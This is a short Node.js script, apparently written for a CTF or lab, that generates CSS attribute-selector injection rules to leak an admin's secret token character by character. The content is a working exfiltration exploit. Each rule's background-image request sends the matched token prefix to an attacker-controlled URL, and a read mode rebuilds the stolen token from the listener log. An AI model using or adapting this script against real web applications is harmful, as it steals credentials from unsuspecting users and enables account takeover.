// CSS attribute-selector leak generator (Phase 2).
//
// Each round, the admin's browser loads the injected CSS. The rule that matches
// the real token prefix+next-char fires its background-image request, and the
// listener logs it. Read the log, extend the known prefix by one character,
// and submit the next round.
//
// Usage:
//   node generate-css.js <known-prefix> [attacker-base-url] > round.css
//   node generate-css.js --read [leaks.log]     # print the reconstructed prefix so far
//
// Examples:
//   node generate-css.js expr_tok_1_ http://10.0.0.5:9000 > round.css
//   node generate-css.js --read ./leaks.log

const fs = require('fs');
const path = require('path');

const CHARSET = 'abcdefghijklmnopqrstuvwxyz0123456789_';
const LEAK_MARK = '/c/';

if (process.argv[2] === '--read') {
  const logFile = process.argv[3] || path.join(__dirname, 'leaks.log');
  const lines = fs.readFileSync(logFile, 'utf8').split('\n');
  let best = '';
  for (const line of lines) {
    const idx = line.indexOf(LEAK_MARK);
    if (idx === -1) continue;
    const candidate = decodeURIComponent(line.slice(idx + LEAK_MARK.length).split(' ')[0]);
    if (candidate.length > best.length) best = candidate;
  }
  console.log(best || '(no leaks logged yet)');
  process.exit(0);
}

const prefix = process.argv[2] || 'expr_tok_1_';
const base = (process.argv[3] || 'http://127.0.0.1:9000').replace(/\/$/, '');

const rules = [...CHARSET].map(
  (c) => `input[value^="${prefix}${c}"]{background-image:url(${base}${LEAK_MARK}${prefix}${c})}`
);

console.log(rules.join('\n'));
